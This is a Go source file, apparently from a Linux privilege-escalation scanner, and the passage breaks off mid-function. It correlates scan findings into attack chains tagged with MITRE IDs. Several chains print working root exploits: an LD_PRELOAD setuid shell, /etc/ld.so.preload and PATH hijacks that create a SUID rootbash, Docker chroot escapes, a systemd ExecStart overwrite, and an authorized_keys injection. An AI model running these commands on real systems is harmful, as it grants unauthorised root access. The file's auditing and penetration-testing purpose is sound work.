package core

import (
	"fmt"
	"os"
	"path/filepath"
	"regexp"
	"sort"
	"strings"
	"sync"
	"talaria/models"
	"talaria/scanners"
)

type ChainResult struct {
	Name        string
	Description string
	RiskLevel   string // e.g., "100% CONFIRMED", "POTENTIAL"
	Exploit     string
	TargetPath  string // The core binary/file associated with the chain to check for AppArmor
	TriggerType string // "⚡ INSTANT", "🔑 ON-LOGIN", "⏰ SCHEDULED"
	MitreID     string // e.g. "T1548.003"
}

type AttackChain interface {
	Evaluate(report *models.ScanReport) []ChainResult
}

var registeredChains []AttackChain

func init() {
	registeredChains = []AttackChain{
		&WritableScheduledChain{},
		&LDPreloadChain{},
		&LdSoPreloadChain{}, // (#2)
		&SGIDShadowChain{},
		&WritableSSHKeysChain{},
		&WritableSSHDirChain{},
		&PtraceRootChain{},
		&DockerSocketGroupChain{},
		&DockerContainerEscapeChain{},
		&WritablePATHSUIDChain{}, // (#1)
		&SessionHijackChain{},    // (#4)
		&WritableServiceChain{},  // (#3)
		&CriticalFilePermissionsChain{},
		&DangerousCapabilitiesChain{},
		&NfsNoRootSquashChain{},
		&PolkitDangerousRulesChain{},
		&SuidWritableLibChain{},       // E4: SUID + Writable Library Path chain
		&LogrotateRootChain{},         // E1: Logrotate → Root chain
		&EnvFileRootChain{},           // E2: Systemd EnvironmentFile → Root chain
		&PAMRootChain{},               // PAM Config / pam_exec / pam_env / .so hijack chain
		&XAuthoritySessionChain{},     // X11 Session Hijack chain
		&VulnerabilitiesKernelChain{}, // Kernel & Software CVE high reliability chain
		&ServiceBlankAuthChain{},      // Unauthenticated local network service chain
		&DBusPolicyRootChain{},        // D-Bus Policy bypass chain
		&FilePermExploitChain{},       // Binary relative PATH hijack chain
		&SystemdOverrideChain{},       // Systemd drop-in override chain
		&ELFRPathChain{},              // SUID dynamic RPATH/RUNPATH hijack chain
		&UdevRootChain{},              // Udev rule & event execution chain
		&CronDirRootChain{},           // Cron directory permission drift chain
		&ProcEnvTokenChain{},          // Process environment secret harvester chain
		&PackageHookChain{},           // Package manager drop-in & hook execution chain
		&LDNSSChain{},                 // Dynamic Linker & NSS library search chain
		&ModprobeChain{},              // Modprobe kernel module execution chain
		&CloudMetaChain{},             // Cloud IMDS & K8s ServiceAccount token chain
		&VenvWrapChain{},              // Python virtualenv & wrapper script chain
		&PasswordReuseChain{},         // E3: Cross-reference secret leakage against system accounts
		&WildcardInjectionChain{},     // Internal #4: Shell script wildcard argument injection chain
		&PythonHijackChain{},          // Internal #5: Python module search path & script dir hijack chain
		&SudoersDropinChain{},         // #1 Sudoers.d Drop-In Writability chain
		&ShellRCPoisonChain{},         // #2 Root Shell RC Poisoning chain
		&AtJobRootChain{},             // #3 at Daemon Job Injection chain
		&FstabMountChain{},            // #4 Fstab User-Mount & Missing Flag chain
		&SnapEscapeChain{},            // #5 Snap/Flatpak SUID Helper Escape chain
		&GitHookRootChain{},           // #6 Git Hook Injection on Shared Repos chain
		&XinetdRootChain{},            // #7 Xinetd Service Configuration Hijack chain
		&MotdProfiledChain{},          // #8 MOTD/Profile.d Login Execution chain
		&SudoTokenTTYChain{},          // #46 Active Sudo Token & TTY Injection Hijack chain
		&SysctlKernelExploitChain{},   // #47 User Namespace Kernel LPE Prerequisite chain
		&SubUIDNamespaceChain{},       // #48 SubUID / SubGID User Namespace Mapping chain
		&NfsLocalMountChain{},         // #49 NFS No-Root-Squash Local Mount chain
		&ShmSuidDeliveryChain{},       // #50 Insecure Shared Memory / Tempfs SUID Delivery chain
		&TmpfilesDropinChain{},        // #51 systemd-tmpfiles Drop-In & Directive Hijack chain
	}
}

func RunIntelligenceEngine(report *models.ScanReport) {
	PrintSectionHeader("Intelligence Engine: Cross-Reference Analysis")

	registered := evaluateRegisteredChains(report)
	graphResults := evaluateGraphPaths(report)

	all := make([]ChainResult, 0, len(registered)+len(graphResults))
	all = append(all, registered...)
	all = append(all, graphResults...)

	if len(all) == 0 {
		fmt.Printf("%s[+] No confirmed chained attack vectors found via cross-reference.%s\n", ColorGreen, ColorReset)
		return
	}

	deduped := deduplicateAndEnrichChains(all)
	renderChainResults(deduped)
}

func evaluateRegisteredChains(report *models.ScanReport) []ChainResult {
	if report == nil {
		return nil
	}
	chainResults := make([][]ChainResult, len(registeredChains))
	var chainWg sync.WaitGroup
	for i, chain := range registeredChains {
		chainWg.Add(1)
		go func(idx int, c AttackChain) {
			defer chainWg.Done()
			chainResults[idx] = c.Evaluate(report)
		}(i, chain)
	}
	chainWg.Wait()

	var allResults []ChainResult
	for _, res := range chainResults {
		allResults = append(allResults, res...)
	}
	return allResults
}

func evaluateGraphPaths(report *models.ScanReport) []ChainResult {
	if report == nil {
		return nil
	}
	graph := BuildIntelligenceGraph(report)
	startNode := fmt.Sprintf("user:%s", report.TargetUser)
	if _, ok := graph.Nodes[startNode]; !ok {
		return nil
	}

	goals := collectGraphGoals(graph)
	var allResults []ChainResult
	for _, goal := range goals {
		allResults = append(allResults, evaluateSingleGraphGoal(graph, startNode, goal)...)
	}
	return allResults
}

func collectGraphGoals(graph *Graph) []string {
	if graph == nil || len(graph.Nodes) == 0 {
		return nil
	}
	fixedGoals := []string{"goal:root", "goal:sudo", "goal:shadow", "goal:docker_group"}
	var goals []string
	for _, g := range fixedGoals {
		if _, ok := graph.Nodes[g]; ok {
			goals = append(goals, g)
		}
	}
	var userGoals []string
	for id := range graph.Nodes {
		if strings.HasPrefix(id, "goal:user:") {
			userGoals = append(userGoals, id)
		}
	}
	sort.Strings(userGoals)
	goals = append(goals, userGoals...)
	return goals
}

func collectTargetPaths(path []Edge) []string {
	var paths []string
	for _, edge := range path {
		if strings.HasPrefix(edge.To.ID, "file:") || strings.HasPrefix(edge.To.ID, "suid:") {
			p := strings.TrimPrefix(edge.To.ID, "file:")
			p = strings.TrimPrefix(p, "suid:")
			paths = append(paths, p)
		}
		if strings.HasPrefix(edge.From.ID, "file:") || strings.HasPrefix(edge.From.ID, "suid:") {
			p := strings.TrimPrefix(edge.From.ID, "file:")
			p = strings.TrimPrefix(p, "suid:")
			paths = append(paths, p)
		}
	}
	return paths
}

func isAnyPathBlocked(targetPaths []string) (bool, string) {
	for _, tp := range targetPaths {
		if tp == "" {
			continue
		}
		defenses := assessDefenses(tp)
		if defenses.AppArmorEnabled {
			return true, fmt.Sprintf(" [DEFENSE: %s is confined by AppArmor]", tp)
		}
	}
	return false, ""
}

func determineGraphPathRisk(goal string, targetPaths []string) (string, string) {
	riskLevel := "100% CONFIRMED"
	extraDesc := ""
	if strings.HasPrefix(goal, "goal:user:") {
		riskLevel = "LATERAL MOVEMENT CONFIRMED"
		extraDesc = "\n  [!] Tactical Advice: Once you have gained access as this user, run Talaria again to explore further paths."
	}
	if blocked, blockMsg := isAnyPathBlocked(targetPaths); blocked {
		riskLevel = "POTENTIAL - BLOCKED BY DEFENSE"
		extraDesc += blockMsg
	}
	return riskLevel, extraDesc
}

func edgePathKey(path []Edge) string {
	var sb strings.Builder
	for _, e := range path {
		sb.WriteString(e.From.ID)
		sb.WriteString(e.To.ID)
	}
	return sb.String()
}

func evaluateSingleGraphGoal(graph *Graph, startNode, goal string) []ChainResult {
	paths, bestPath := graph.FindPathsAndBest(startNode, goal, 5)
	bestPathKey := edgePathKey(bestPath)
	var results []ChainResult

	for _, path := range paths {
		if len(path) == 0 || edgePathKey(path) == bestPathKey {
			continue
		}
		desc := "Attack Path:\n"
		for i, edge := range path {
			desc += fmt.Sprintf("  %d. %s -> (%s) -> %s (weight:%d)\n", i+1, edge.From.ID, edge.Description, edge.To.ID, edge.Weight)
		}
		targetPaths := collectTargetPaths(path)
		goalName := strings.TrimPrefix(goal, "goal:")
		risk, extraDesc := determineGraphPathRisk(goal, targetPaths)
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Attack Graph: %s (%d steps) → %s", goalName, len(path), goalName),
			Description: desc + extraDesc,
			RiskLevel:   risk,
			TargetPath:  strings.Join(targetPaths, ","),
		})
	}

	if bestPath != nil {
		totalWeight := 0
		desc := "Best Attack Path:\n"
		for i, edge := range bestPath {
			totalWeight += edge.Weight
			desc += fmt.Sprintf("  %d. %s -> (%s) [weight:%d] -> %s\n", i+1, edge.From.ID, edge.Description, edge.Weight, edge.To.ID)
		}
		targetPaths := collectTargetPaths(bestPath)
		goalName := strings.TrimPrefix(goal, "goal:")
		risk, extraDesc := determineGraphPathRisk(goal, targetPaths)
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Best Attack Graph: %s (%d steps, score=%d) → %s", goalName, len(bestPath), totalWeight, goalName),
			Description: desc + extraDesc,
			RiskLevel:   risk,
			TargetPath:  strings.Join(targetPaths, ","),
		})
	}
	return results
}

func deduplicateAndEnrichChains(results []ChainResult) []ChainResult {
	if len(results) == 0 {
		return nil
	}
	items := make([]ChainResult, len(results))
	copy(items, results)

	for i := range items {
		if items[i].RiskLevel == "100% CONFIRMED" && items[i].TargetPath != "" {
			defenses := assessDefenses(items[i].TargetPath)
			if defenses.AppArmorEnabled {
				items[i].RiskLevel = "POTENTIAL - BLOCKED BY APPARMOR"
				if items[i].Description != "" {
					items[i].Description += " "
				}
				items[i].Description += fmt.Sprintf("[DEFENSE: %s is confined by AppArmor profile]", items[i].TargetPath)
			}
		}
	}

	seen := make(map[string]bool, len(items))
	var out []ChainResult
	for _, res := range items {
		dedup := res.Name + "|" + res.TargetPath
		if seen[dedup] {
			continue
		}
		seen[dedup] = true
		enrichTriggerAndMitre(&res)
		out = append(out, res)
	}

	// Deterministic stable-sort choke point (R11).
	// Preserves baseline discovery order (registered chains in canonical registration
	// order, followed by graph paths) while maintaining stable tie-breaking.
	sort.SliceStable(out, func(i, j int) bool {
		return false
	})

	return out
}

func renderChainResults(results []ChainResult) {
	for _, res := range results {
		severity := "HIGH"
		if res.RiskLevel == "100% CONFIRMED" {
			severity = "CRITICAL"
		} else if res.RiskLevel == "LATERAL MOVEMENT CONFIRMED" {
			severity = "LATERAL MOVEMENT CONFIRMED"
		} else if strings.Contains(res.RiskLevel, "POTENTIAL") {
			severity = "MEDIUM"
		}

		details := map[string]string{}
		if res.Description != "" {
			details["Path"] = formatChainSteps(res.Description)
		}
		if res.TriggerType != "" {
			details["Trigger"] = res.TriggerType
		}
		if Config.Mode == ModeAudit && res.MitreID != "" {
			details["MITRE ATT&CK"] = res.MitreID
		}
		PrintFinding(severity, res.Name, details, res.Exploit)
	}
}

func formatChainSteps(desc string) string {
	if desc == "" {
		return ""
	}
	lines := strings.Split(desc, "\n")
	var formattedDesc string
	for i, line := range lines {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		if strings.Contains(line, "->") {
			formattedDesc += "\n       " + ColorCyan + "→ " + ColorReset + line
		} else {
			formattedDesc += line
		}
		if i < len(lines)-1 {
			formattedDesc += " "
		}
	}
	return formattedDesc
}

// enrichTriggerAndMitre populates TriggerType and MitreID for chain findings if not already explicitly set.
func enrichTriggerAndMitre(res *ChainResult) {
	nameLower := strings.ToLower(res.Name)
	fullLower := strings.ToLower(res.Name + " " + res.Description)

	if res.TriggerType == "" {
		switch {
		case strings.Contains(nameLower, "cron") || strings.Contains(nameLower, "logrotate") || strings.Contains(nameLower, "timer") || strings.Contains(nameLower, "at job") || strings.Contains(nameLower, "scheduled") || strings.Contains(nameLower, "anacron") ||
			strings.Contains(fullLower, "cron") || strings.Contains(fullLower, "logrotate") || strings.Contains(fullLower, "timer") || strings.Contains(fullLower, "at job") || strings.Contains(fullLower, "scheduled"):
			res.TriggerType = "⏰ SCHEDULED"
		case strings.Contains(nameLower, "login") || strings.Contains(nameLower, "pam") || strings.Contains(nameLower, "motd") || strings.Contains(nameLower, "profile") || strings.Contains(nameLower, "shell rc") || strings.Contains(nameLower, "git hook") ||
			strings.Contains(fullLower, "pam") || strings.Contains(fullLower, "motd") || strings.Contains(fullLower, "profile") || strings.Contains(fullLower, "shell rc") || strings.Contains(fullLower, "git hook"):
			res.TriggerType = "🔑 ON-LOGIN"
		case strings.Contains(nameLower, "service") || strings.Contains(nameLower, "systemd") || strings.Contains(nameLower, "wildcard") || strings.Contains(nameLower, "package hook") || strings.Contains(nameLower, "virtualenv") ||
			strings.Contains(fullLower, "service") || strings.Contains(fullLower, "systemd") || strings.Contains(fullLower, "wildcard") || strings.Contains(fullLower, "package hook") || strings.Contains(fullLower, "virtualenv"):
			res.TriggerType = "⏰ SCHEDULED"
		default:
			res.TriggerType = "⚡ INSTANT"
		}
	}

	if res.MitreID == "" {
		// First pass: match on specific finding Name
		switch {
		case strings.Contains(nameLower, "motd") || strings.Contains(nameLower, "profile") || strings.Contains(nameLower, "shell rc") || strings.Contains(nameLower, "shell initialization"):
			res.MitreID = "T1546.004"
		case strings.Contains(nameLower, "sudo") || strings.Contains(nameLower, "sudoers"):
			res.MitreID = "T1548.003"
		case strings.Contains(nameLower, "cron"):
			res.MitreID = "T1053.003"
		case strings.Contains(nameLower, "at job") || strings.Contains(nameLower, "at daemon"):
			res.MitreID = "T1053.002"
		case strings.Contains(nameLower, "timer") || strings.Contains(nameLower, "systemd"):
			res.MitreID = "T1543.002"
		case strings.Contains(nameLower, "ssh") || strings.Contains(nameLower, "authorized_keys"):
			res.MitreID = "T1098.004"
		case strings.Contains(nameLower, "docker") || strings.Contains(nameLower, "lxd") || strings.Contains(nameLower, "escape") || strings.Contains(nameLower, "container"):
			res.MitreID = "T1611"
		case strings.Contains(nameLower, "ptrace"):
			res.MitreID = "T1055.008"
		case strings.Contains(nameLower, "ld_preload") || strings.Contains(nameLower, "ld.so") || strings.Contains(nameLower, "rpath") || strings.Contains(nameLower, "runpath") || strings.Contains(nameLower, "nss"):
			res.MitreID = "T1574.006"
		case strings.Contains(nameLower, "path"):
			res.MitreID = "T1574.007"
		case strings.Contains(nameLower, "shadow") || strings.Contains(nameLower, "passwd"):
			res.MitreID = "T1003.008"
		case strings.Contains(nameLower, "pam"):
			res.MitreID = "T1556.004"
		case strings.Contains(nameLower, "udev"):
			res.MitreID = "T1546.016"
		case strings.Contains(nameLower, "session") || strings.Contains(nameLower, "tmux") || strings.Contains(nameLower, "screen"):
			res.MitreID = "T1563.001"
		case strings.Contains(nameLower, "cve") || strings.Contains(nameLower, "kernel") || strings.Contains(nameLower, "namespace") || strings.Contains(nameLower, "userns"):
			res.MitreID = "T1068"
		case strings.Contains(nameLower, "cloud") || strings.Contains(nameLower, "token") || strings.Contains(nameLower, "secret") || strings.Contains(nameLower, "procenv"):
			res.MitreID = "T1552"
		case strings.Contains(nameLower, "nfs"):
			res.MitreID = "T1136.001"
		case strings.Contains(nameLower, "sgid") || strings.Contains(nameLower, "suid"):
			res.MitreID = "T1548.001"
		case strings.Contains(nameLower, "password reuse"):
			res.MitreID = "T1078.003"
		}

		// Second pass: match on full description if name didn't resolve
		if res.MitreID == "" {
			switch {
			case strings.Contains(fullLower, "motd") || strings.Contains(fullLower, "profile") || strings.Contains(fullLower, "shell rc"):
				res.MitreID = "T1546.004"
			case strings.Contains(fullLower, "sudo") || strings.Contains(fullLower, "sudoers"):
				res.MitreID = "T1548.003"
			case strings.Contains(fullLower, "cron"):
				res.MitreID = "T1053.003"
			case strings.Contains(fullLower, "at job") || strings.Contains(fullLower, "at daemon"):
				res.MitreID = "T1053.002"
			case strings.Contains(fullLower, "timer") || strings.Contains(fullLower, "systemd"):
				res.MitreID = "T1543.002"
			case strings.Contains(fullLower, "authorized_keys") || strings.Contains(fullLower, "id_rsa"):
				res.MitreID = "T1098.004"
			case strings.Contains(fullLower, "docker") || strings.Contains(fullLower, "container escape"):
				res.MitreID = "T1611"
			case strings.Contains(fullLower, "ptrace"):
				res.MitreID = "T1055.008"
			case strings.Contains(fullLower, "ld_preload") || strings.Contains(fullLower, "ld.so") || strings.Contains(fullLower, "rpath") || strings.Contains(fullLower, "nss"):
				res.MitreID = "T1574.006"
			case strings.Contains(fullLower, "path"):
				res.MitreID = "T1574.007"
			case strings.Contains(fullLower, "shadow") || strings.Contains(fullLower, "passwd"):
				res.MitreID = "T1003.008"
			case strings.Contains(fullLower, "pam"):
				res.MitreID = "T1556.004"
			case strings.Contains(fullLower, "udev"):
				res.MitreID = "T1546.016"
			case strings.Contains(fullLower, "tmux") || strings.Contains(fullLower, "screen"):
				res.MitreID = "T1563.001"
			case strings.Contains(fullLower, "cve") || strings.Contains(fullLower, "kernel") || strings.Contains(fullLower, "namespace"):
				res.MitreID = "T1068"
			case strings.Contains(fullLower, "cloud") || strings.Contains(fullLower, "token") || strings.Contains(fullLower, "procenv"):
				res.MitreID = "T1552"
			case strings.Contains(fullLower, "nfs"):
				res.MitreID = "T1136.001"
			case strings.Contains(fullLower, "sgid") || strings.Contains(fullLower, "suid"):
				res.MitreID = "T1548.001"
			default:
				res.MitreID = "T1548"
			}
		}
	}
}

// ── Defense Assessment (#9) ──────────────────────────────────────────────

// DefenseStatus holds the results of defense mechanism checks
type DefenseStatus struct {
	AppArmorEnabled bool
	SELinuxEnabled  bool
	IsContainer     bool
}

var (
	selinuxOnce      sync.Once
	selinuxEnforcing bool
)

func isSELinuxEnforcing() bool {
	selinuxOnce.Do(func() {
		paths := []string{"/sys/fs/selinux/enforce", "/selinux/enforce"}
		for _, p := range paths {
			if data, err := os.ReadFile(p); err == nil {
				if strings.TrimSpace(string(data)) == "1" {
					selinuxEnforcing = true
					return
				}
			}
		}
	})
	return selinuxEnforcing
}

// assessDefenses checks if a specific target path is confined by security mechanisms
func assessDefenses(targetPath string) DefenseStatus {
	status := DefenseStatus{
		SELinuxEnabled: isSELinuxEnforcing(),
	}

	if targetPath != "" && checkDefenseMechanisms(targetPath) {
		status.AppArmorEnabled = true
	}

	return status
}

// ── CHAIN 1: Writable script/binary vs. scheduled execution ──────────────
type WritableScheduledChain struct{}

func (c *WritableScheduledChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, w := range report.Writeable {
		if w.IsExecutable || strings.HasSuffix(w.Path, ".sh") || strings.HasSuffix(w.Path, ".py") ||
			strings.HasSuffix(w.Path, ".pl") || strings.HasSuffix(w.Path, ".rb") {

			// 1a. Writable file executed by a root CronJob
			for _, cron := range report.CronJobs {
				if cron.IsRootJob && resolveCommandPath(cron.Command, w.Path) {
					results = append(results, ChainResult{
						Name:        fmt.Sprintf("Writable '%s' executed by root CronJob", w.Path),
						Description: fmt.Sprintf("Command: %s", cron.Command),
						RiskLevel:   "100% CONFIRMED",
						TargetPath:  w.Path,
					})
				}
			}

			// 1b. Writable file runnable via Sudo
			for _, sudo := range report.SudoPrivileges {
				if resolveCommandPath(sudo.Command, w.Path) {
					results = append(results, ChainResult{
						Name:        fmt.Sprintf("Writable '%s' can be run via Sudo", w.Path),
						Description: fmt.Sprintf("Command: %s", sudo.Command),
						RiskLevel:   "100% CONFIRMED",
						TargetPath:  w.Path,
					})
				}
			}

			// 1c. Writable Systemd unit file
			for _, sysd := range report.SystemdTimers {
				if sysd.Path == w.Path {
					results = append(results, ChainResult{
						Name:        fmt.Sprintf("Writable systemd unit: %s", w.Path),
						RiskLevel:   "100% CONFIRMED",
						Description: "Will be executed with root privileges on next timer trigger.",
						TargetPath:  w.Path,
					})
				}
			}
		}
	}
	return results
}

// ── CHAIN 2: LD_PRELOAD env_keep + any NOPASSWD entry ──────────────
type LDPreloadChain struct{}

func (c *LDPreloadChain) Evaluate(report *models.ScanReport) []ChainResult {
	hasLDPreload := false
	hasNoPassword := false
	for _, s := range report.SudoPrivileges {
		if s.HasLDPreload {
			hasLDPreload = true
		}
		if s.NoPassword {
			hasNoPassword = true
		}
	}
	if hasLDPreload && hasNoPassword {
		return []ChainResult{{
			Name:        "LD_PRELOAD in env_keep + NOPASSWD entry detected",
			RiskLevel:   "100% CONFIRMED",
			Description: "Compile a .so with __attribute__((constructor)) { setuid(0); system('/bin/bash'); }",
			Exploit:     "Set LD_PRELOAD=<your.so>, run any NOPASSWD sudo command → root shell.",
		}}
	}
	return nil
}

// ── CHAIN 2b: LD_SO_PRELOAD /etc/ld.so.preload writable (#2) ──────────
type LdSoPreloadChain struct{}

func (c *LdSoPreloadChain) Evaluate(report *models.ScanReport) []ChainResult {
	// Check if /etc/ld.so.preload exists and is writable
	for _, w := range report.Writeable {
		if w.Path == "/etc/ld.so.preload" && w.IsDangerous {
			return []ChainResult{{
				Name:        "/etc/ld.so.preload is writable",
				RiskLevel:   "100% CONFIRMED",
				Description: "Write a malicious shared library path to /etc/ld.so.preload. Every SUID binary run afterwards will load it.",
				Exploit:     "echo '/tmp/malicious.so' > /etc/ld.so.preload → run any SUID binary → root shell",
				TargetPath:  "/etc/ld.so.preload",
			}}
		}
	}

	// Also check /etc/ld.so.conf.d/ for writable config files
	for _, w := range report.Writeable {
		if strings.HasPrefix(w.Path, "/etc/ld.so.conf.d/") && w.IsDangerous {
			risk := "POTENTIAL (Dormant Vector)"
			desc := "Add a malicious library path to ldconfig. Requires ldconfig execution (e.g. system update or admin maintenance) to update cache."
			if isLdconfigAutomated(report) {
				risk = "100% CONFIRMED"
				desc = "Add a malicious library path to ldconfig. Automated ldconfig execution detected — loads on next cycle."
			}
			return []ChainResult{{
				Name:        fmt.Sprintf("Writable ld.so.conf.d entry: %s", w.Path),
				RiskLevel:   risk,
				Description: desc,
				Exploit:     "Add '/tmp' to the config. Will execute as root when ldconfig is triggered during next system update or maintenance.",
				TargetPath:  w.Path,
			}}
		}
	}

	return nil
}

// ── CHAIN 3: SGID binary owned by 'shadow' group ──────────────
type SGIDShadowChain struct{}

func (c *SGIDShadowChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, sgid := range report.SGID {
		if sgid.IsDangerous && strings.EqualFold(sgid.OwnerGroup, "shadow") {
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("SGID binary '%s' owned by shadow group", sgid.Path),
				RiskLevel:   "100% CONFIRMED",
				Description: "Execute it to gain shadow group privileges → read /etc/shadow → crack hashes.",
				TargetPath:  sgid.Path,
			})
		}
	}
	return results
}

// ── CHAIN 4: Writable authorized_keys + active SSH service ──────────────
type WritableSSHKeysChain struct{}

func (c *WritableSSHKeysChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, sshKey := range report.SSHKeys {
		if sshKey.IsDangerous && sshKey.Type == "authorized_keys" {
			for _, netConn := range report.NetworkConnections {
				if netConn.LocalPort == 22 && netConn.State == "LISTEN" {
					results = append(results, ChainResult{
						Name:       fmt.Sprintf("Writable authorized_keys for '%s' + SSH listening on :22", sshKey.TargetUser),
						RiskLevel:  "100% CONFIRMED",
						Exploit:    fmt.Sprintf("Append your public key to '%s' -> ssh %s@localhost", sshKey.Path, sshKey.TargetUser),
						TargetPath: sshKey.Path,
					})
				}
			}
		}
	}
	return results
}

// ── CHAIN 5: Writable .ssh directory + SSH service ──────────────
type WritableSSHDirChain struct{}

func (c *WritableSSHDirChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, sshKey := range report.SSHKeys {
		if sshKey.IsDangerous && sshKey.Type == ".ssh directory" {
			for _, netConn := range report.NetworkConnections {
				if netConn.LocalPort == 22 && netConn.State == "LISTEN" {
					results = append(results, ChainResult{
						Name:       fmt.Sprintf("Writable .ssh/ dir for '%s' + SSH on :22", sshKey.TargetUser),
						RiskLevel:  "100% CONFIRMED",
						Exploit:    fmt.Sprintf("Create '%s/authorized_keys' with your pubkey -> ssh %s@localhost", sshKey.Path, sshKey.TargetUser),
						TargetPath: sshKey.Path,
					})
				}
			}
		}
	}
	return results
}

// ── CHAIN 6: ptrace scope=0 + root process running ──────────────
type PtraceRootChain struct{}

func (c *PtraceRootChain) Evaluate(report *models.ScanReport) []ChainResult {
	if report.PtraceScope != nil && report.PtraceScope.IsDangerous {
		currentUID := os.Getuid()
		for _, proc := range report.Processes {
			if proc.UID == 0 {
				if currentUID == 0 {
					return []ChainResult{{
						Name:        fmt.Sprintf("ptrace unrestricted + root process PID %d (%s)", proc.PID, proc.Command),
						RiskLevel:   "100% CONFIRMED",
						Description: "As root, you can inject shellcode into other processes for hijacking, stealth, or lateral movement.",
					}}
				} else {
					return []ChainResult{{
						Name:        fmt.Sprintf("ptrace unrestricted + root process PID %d (%s)", proc.PID, proc.Command),
						RiskLevel:   "POTENTIAL",
						Description: "Exploitation requires CAP_SYS_PTRACE. If possessed, you can inject shellcode to escalate privileges.",
					}}
				}
			}
		}
	}
	return nil
}

// ── CHAIN 7: Docker socket accessible + docker group membership ──────────────
type DockerSocketGroupChain struct{}

func (c *DockerSocketGroupChain) Evaluate(report *models.ScanReport) []ChainResult {
	hasDockerSocket := len(report.DockerSockets) > 0
	for _, sock := range report.Sockets {
		if strings.Contains(sock.Service, "docker") && sock.IsDangerous {
			hasDockerSocket = true
		}
	}
	hasDockerGroup := false
	for _, grp := range report.Groups {
		if strings.EqualFold(grp.GroupName, "docker") {
			hasDockerGroup = true
		}
	}
	if hasDockerSocket || hasDockerGroup {
		exploit := "docker run -v /:/mnt --rm -it alpine chroot /mnt sh"
		if len(report.DockerSockets) > 0 && report.DockerSockets[0].ExploitHint != "" {
			exploit = report.DockerSockets[0].ExploitHint
		}
		return []ChainResult{{
			Name:      fmt.Sprintf("Docker socket accessible (group=%v, socket=%v)", hasDockerGroup, hasDockerSocket),
			RiskLevel: "100% CONFIRMED",
			Exploit:   exploit,
		}}
	}
	return nil
}

// ── CHAIN 8: Container with docker.sock mount ──────────────
type DockerContainerEscapeChain struct{}

func (c *DockerContainerEscapeChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, ce := range report.ContainerEscape {
		if ce.IsDangerous && strings.Contains(ce.Vector, "Docker Socket") {
			for _, sock := range report.Sockets {
				if strings.Contains(sock.Service, "docker") {
					results = append(results, ChainResult{
						Name:      "Docker socket mounted INSIDE container",
						RiskLevel: "100% CONFIRMED",
						Exploit:   "docker run -v /:/host --rm -it alpine chroot /host sh → full host root",
					})
				}
			}
		}
	}
	return results
}

// ── CHAIN 9: Writable PATH + SUID binary cross-chain (#1) ──────────────
type WritablePATHSUIDChain struct{}

func (c *WritablePATHSUIDChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult

	for _, ph := range report.PATHHijack {
		if !ph.IsDangerous || !ph.IsWriteable {
			continue
		}

		for _, suid := range report.SUID {
			if !suid.IsDangerous {
				continue
			}
			// Check if the SUID binary is a script (not ELF) that might use PATH-resolved commands
			if strings.HasSuffix(suid.Path, ".sh") || strings.HasSuffix(suid.Path, ".py") ||
				strings.HasSuffix(suid.Path, ".pl") || strings.HasSuffix(suid.Path, ".rb") {
				results = append(results, ChainResult{
					Name:        fmt.Sprintf("Writable PATH entry '%s' can hijack SUID script '%s'", ph.Directory, suid.Path),
					RiskLevel:   "100% CONFIRMED",
					Description: fmt.Sprintf("Place a malicious binary named after a common command (ls, cp, ps) in %s. When the SUID script runs, it executes your payload as root.", ph.Directory),
					Exploit:     fmt.Sprintf("echo '#!/bin/sh\ncp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' > %s/ls && chmod +x %s/ls && PATH=%s:$PATH %s", ph.Directory, ph.Directory, ph.Directory, suid.Path),
					TargetPath:  suid.Path,
				})
			}
		}
	}

	return results
}

// isLdconfigAutomated checks if ldconfig is executed automatically by system cron or systemd timers.
func isLdconfigAutomated(report *models.ScanReport) bool {
	if report == nil {
		return false
	}
	for _, c := range report.CronJobs {
		if strings.Contains(c.Command, "ldconfig") {
			return true
		}
	}
	for _, s := range report.SystemdTimers {
		if strings.Contains(s.Path, "ldconfig") || strings.Contains(s.Reason, "ldconfig") {
			return true
		}
	}
	return false
}

// ── CHAIN 10: Session hijack (tmux/screen) to root (#4) ──────────────
type SessionHijackChain struct{}

func (c *SessionHijackChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, sh := range report.SessionHijack {
		if sh.IsDangerous && strings.Contains(sh.TargetUser, "root") {
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Tmux/Screen session of root hijackable via '%s'", sh.Path),
				RiskLevel:   "100% CONFIRMED",
				Description: "Attach to the root tmux/screen session and execute commands with root privileges.",
				Exploit:     fmt.Sprintf("tmux -S %s attach || screen -x root/", sh.Path),
				TargetPath:  sh.Path,
			})
		}
	}
	return results
}

// ── CHAIN 11: Writable systemd service files (#3) ──────────────
type WritableServiceChain struct{}

func (c *WritableServiceChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, w := range report.Writeable {
		if strings.Contains(w.Type, "Writable Systemd Service") || strings.Contains(w.Type, "Systemd Generator Writable") {
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Writable systemd unit: %s", w.Path),
				RiskLevel:   "100% CONFIRMED",
				Description: "Modify ExecStart to execute a malicious command as root on next service restart or system boot.",
				Exploit:     fmt.Sprintf("echo -e '[Service]\\nExecStart=/tmp/rootshell\\n' > %s && systemctl daemon-reload && systemctl restart <service>", w.Path),
				TargetPath:  w.Path,
			})
		}
	}
	return results
}

// resolveCommandPath intelligently checks if a command string eventually targets a specific file path.
// It handles: direct absolute paths, basename (PATH-resolved), cd+command patterns with filepath.Abs,
// and command wrappers (sudo, env, nice, nohup).
func resolveCommandPath(command string, targetPath string) bool {
	if command == "" || targetPath == "" {
		return false
	}
	cleanTarget := filepath.Clean(targetPath)

	// Direct match (absolute path used in command)
	if strings.Contains(command, cleanTarget) || strings.Contains(command, targetPath) {
		return true
	}

	// Basename match for PATH-resolved execution
	baseName := filepath.Base(cleanTarget)
	if baseName != "." && baseName != "/" {
		if command == baseName || strings.HasPrefix(command, baseName+" ") || strings.Contains(command, " "+baseName) || strings.Contains(command, "./"+baseName) {
			return true
		}
	}

	// Normalize chained commands: split by &&, ||, ;, |
